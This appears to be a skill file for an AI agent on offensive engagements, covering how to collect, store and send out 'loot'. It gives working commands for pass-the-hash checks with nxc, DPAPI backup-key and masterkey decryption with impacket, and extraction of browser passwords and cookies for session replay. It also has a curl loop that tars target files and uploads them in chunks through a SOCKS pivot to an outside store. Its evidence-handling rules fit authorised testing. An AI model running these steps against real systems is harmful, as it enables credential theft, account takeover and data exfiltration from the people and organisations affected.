---
name: loot-exfil
description: Invoke when taking files, credentials or database rows, and before writing the report.
---

# Loot and evidence

Loot is proof first, data second. Keep both, but never let the second break the first.

## Layout

```
loot/
  <host>/
    files/        raw pulled files, original names
    creds.txt     user:pass / user:hash / token — one per line, source in comment
    hashes.txt    bare hash per line for hashcat
    notes.md      what it is, where it came from, what proves it
```

## Rules

1. **Snapshot before you touch.** If the target allows it, copy first and analyse
   from the copy. Editing a file you found destroys evidence.
2. **Hash every pull**: `sha256sum <file>` into `notes.md` — the report cites the
   hash, not just the path.
3. **Record the command** that produced each artefact. `curl -o loot/...` without
   the request logged in the fact is unverifiable later.
4. **Small-to-large.** Prove the source with a row/file count (`head -5`,
   `wc -l`), then pull. Never `SELECT *` blind into a 40 KB context.
5. **Secrets are redacted in facts, full in `creds.txt`.** A fact that quotes a
   live token should say whether it is still valid.
6. **Volume cap.** Over ~20 MB, keep the file and only a hash + first lines in the
   fact; note where it sits (or upload it to the operation store).

## Credentials and hashes

`creds.txt` is one line per credential with the source in a comment:

```
# secretsdump 10.0.0.5, 2026-11-02T03:14Z
svc_sql:8f3c...c21a
alice:Password1!
```

- Keep the NT hash even after cracking; pass-the-hash outlives the plaintext.
- Verify before filing: `nxc smb <host> -u <user> -H <hash> -x whoami`. An
  exported hash nobody tested is a candidate, not a credential.
- `hashcat --identify loot/<host>/hashes.txt` picks the mode; do not hand-guess.
  Keep the bare hash there (`user:hash` lines belong in `creds.txt`).
  Modes and the crack command are in the `ad-attack` skill.
- A DPAPI masterkey, a `.pfx` and a browser cookie are credentials too — same
  treatment, same verification.

## DPAPI (Windows)

Needs either the user's password/hash or the domain backup key. Masterkeys without
one of those are ciphertext.

```sh
cd loot/<host>/files
impacket-dpapi backupkeys -t '<dom>/<u>@<dc>' -hashes :<nt> --export      # writes backupkeys.pvk
impacket-dpapi masterkey -file masterkey -sid S-1-5-21-... -pvk backupkeys.pvk
impacket-dpapi credential -file cred -key <hex key from masterkey>
impacket-dpapi unprotect -file blob -key <hex key> -outfile blob.clear
```

- The domain backup key (`-pvk`) decrypts every masterkey in the domain; get it
  from a DC, not a workstation.
- `masterkey` prints the decrypted key as hex; that is what `credential`/`unprotect`
  take, and neither has a `-masterkey` switch.
- `impacket-dpapidump` over a live session is faster than file-by-file when you already
  hold an admin shell; still copy the files before decrypting.
- A masterkey without its SID is useless — record the SID with the file.

## Browser artifacts

Close the browser, or copy the whole profile; SQLite `-wal`/`-shm` hold the newest
rows when it is open.

| Browser | Files |
|---|---|
| Chrome/Edge | `Local State`, `Default/Login Data`, `Default/Cookies`, `Default/Web Data` |
| Firefox | `logins.json`, `key4.db`, `cookies.sqlite` |

- Chrome's `Local State` holds `os_crypt.encrypted_key` (base64, strip the `DPAPI`
  prefix, unprotect it) — that key decrypts `Login Data` v10/v11 AES-GCM blobs.
  This only works as the same Windows user, or with DPAPI offline.
- Firefox `key4.db` + `logins.json` decrypt with the primary password, empty by
  default.
- `sqlite3` is in the image; still query a copy, never the live file.
- Cookies are enough for a session replay: note domain, expiry and whether the
  cookie is `HttpOnly`/`Secure` before reusing it.

## Chunked exfil over the pivot

One stream through a dead-slow pivot will stall; split and checksum first.

```sh
cd loot/<host>/files && tar czf - . | split -b 4M - ../chunk.
cd .. && sha256sum chunk.* > chunks.sha256
for f in chunk.*; do
  curl -sS --socks5-hostname 127.0.0.1:1080 --limit-rate 2M -T "$f" \
    https://<store>/<op>/<host>/$f || break
done
```

- `--socks5-hostname` resolves DNS through the proxy; `--socks5` leaks the local
  resolver. Same rule as the opsec pool.
- Reassembly: `sha256sum -c chunks.sha256 && cat chunk.* | tar xz`.
- Keep a manifest with sizes and hashes in the fact; a chunk that failed is visible
  there, not in a half-extracted tree.
- `base64 -w0 <file>` when the channel is text-only, and say that it was base64 on
  the wire (it changes the hash of what the store sees).

## Verification before report

- Re-read the file/row after pulling; a truncated pull is a false finding.
- Cross-check the credential works (`nxc`, `curl -u`, app login) — an
  exported hash nobody tested is a candidate, not a credential.
- Note what was **written/created** on the target versus only read; cleanup differs.

## Smoke path

```sh
mkdir -p loot/<host>/files && cp <artifact> loot/<host>/files/
sha256sum loot/<host>/files/<artifact> | tee -a loot/<host>/notes.md
nxc smb <host> -u <user> -H <hash> -x whoami
```
